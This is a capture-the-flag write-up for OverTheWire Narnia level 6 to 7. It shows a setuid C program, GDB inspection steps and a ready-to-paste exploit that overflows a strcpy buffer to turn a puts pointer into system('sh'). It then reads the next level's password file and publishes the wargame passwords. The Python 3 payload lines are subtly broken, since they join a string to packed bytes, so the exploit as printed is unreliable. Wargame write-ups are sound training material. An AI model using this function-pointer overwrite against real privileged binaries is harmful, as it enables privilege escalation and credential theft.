---
title: "OverTheWire Narnia — Level 6 → 7"
description: "A step by step tutorial for OverTheWire Narnia Level 6 → 7."
pubDate: "2024-06-29"
slug: "overTheWire-Narnia-Level-6-to-7"
category: "Pwn"
series: "narnia"
seriesOrder: 7
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "got-overwrite", "suid", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia7.html"
comments: true
readingTime: 2
---

## Login

Log in with the password from Level 5 → 6 (my run gave `neezoCaeng`):

```bash
ssh narnia6@narnia.labs.overthewire.org -p 2226
# password: neezoCaeng
````

---

## Task

Binary to exploit: **`/narnia/narnia6`**

The program accepts **two arguments**. Internally, it stores them in small buffers (`b1`, `b2`) and then calls a **function pointer `fp`**, which is initially set to point to `puts()`.
By overflowing one of the arguments, we can **overwrite the function pointer** and redirect execution.

---

## Source Code

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

extern char **environ;

unsigned long get_sp(void) {
    __asm__("movl %esp,%eax\n\t"
            "and $0xff000000, %eax");
}

int main(int argc, char *argv[]){
    char b1[8], b2[8];
    int (*fp)(char *);
    int i;

    fp = puts;
    i = 1;

    if(argc!=3){
        printf("%s b1 b2\n", argv[0]);
        exit(-1);
    }

    /* clear environment */
    for(i=0; environ[i] != NULL; i++)
        memset(environ[i], '\0', strlen(environ[i]));

    /* clear arguments */
    for(i=3; argv[i] != NULL; i++)
        memset(argv[i], '\0', strlen(argv[i]));

    strcpy(b1,argv[1]);
    strcpy(b2,argv[2]);

    if(((unsigned long)fp & 0xff000000) == get_sp())
        exit(-1);

    setreuid(geteuid(),geteuid());
    fp(b1);

    exit(1);
}
```

---

## A little bit of Theory

* `fp` is initialized as pointer to **`puts`**.
* The second argument (`argv[2]`) is copied into `b2` using `strcpy` without bounds checks. Since `b2` is only 8 bytes, long input will **overflow into adjacent memory** — including `fp`.
* If we overwrite `fp` with the address of **`system()`**, then the call `fp(b1)` becomes `system(b1)`.
* If `b1` contains the string `"sh"`, we get a shell with **narnia7 privileges**.

**Key notes:**

* The program erases environment and extra args, so we cannot rely on env-passed shellcode.
* This is a **classic function pointer overwrite** attack.

---

## Step-by-step Solution

### 1) Inspect the binary in GDB

```bash
gdb /narnia/narnia6
```

Disassemble `main` and set a breakpoint just before the call `fp(b1)`:

```gdb
(gdb) disas main
(gdb) break *main+319
```

Run with dummy args:

```gdb
(gdb) run AAAA BBBB
```

Dump the stack around `$esp`:

```gdb
(gdb) x/16wx $esp
```

> You’ll see both arguments (`AAAA`, `BBBB`) and the pointer to `puts` stored in memory.

---

### 2) Find `system()` address

```gdb
(gdb) p system
$1 = {<text variable, no debug info>} 0xf7e4c850 <system>
```

Record this value — it will replace `fp`.

---

### 3) Craft payloads

* `argv[1]` = `"sh;" + padding` (this will be executed by `system`)
* `argv[2]` = overflow string to overwrite `fp` with `system()` address.

Example run:

```bash
./narnia6 $(python3 -c 'print("sh;" + "A"*5)') $(python3 -c 'import struct;print("B"*4 + struct.pack("<I", 0xf7e4c850))')
```

> Replace `0xf7e4c850` with the actual `system` address from your GDB session.

---

### 4) Verify exploit

```bash
whoami
# narnia7
cat /etc/narnia_pass/narnia7
```

My run gave:

```
ahkiaziphu
```

---

## Password

> This is the password from **my run**. Yours may differ depending on server snapshot:

```
ahkiaziphu
```

---

## Troubleshooting

* **Segmentation fault before shell** → Wrong overwrite alignment. Try adjusting padding in `argv[1]` and `argv[2]`.
* **No shell, just prints “sh”** → `fp` wasn’t overwritten. Recheck the offset and confirm your system() address.
* **Illegal instruction** → You may have corrupted the stack with bad bytes. Ensure your overwrite is exact and only touches `fp`.

---

## Copy-paste Quick Exploit

```bash
system_addr=0xf7e4c850   # replace with the address from your GDB
/narnia/narnia6 $(python3 -c 'print("sh;" + "A"*5)') $(python3 -c "import struct;print('B'*4 + struct.pack('<I', $system_addr))")
whoami
cat /etc/narnia_pass/narnia7
```

---

**Congrats 🎉** You exploited a **function pointer overwrite** to redirect execution from `puts` to `system("sh")`. On to **Level 7 → 8**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

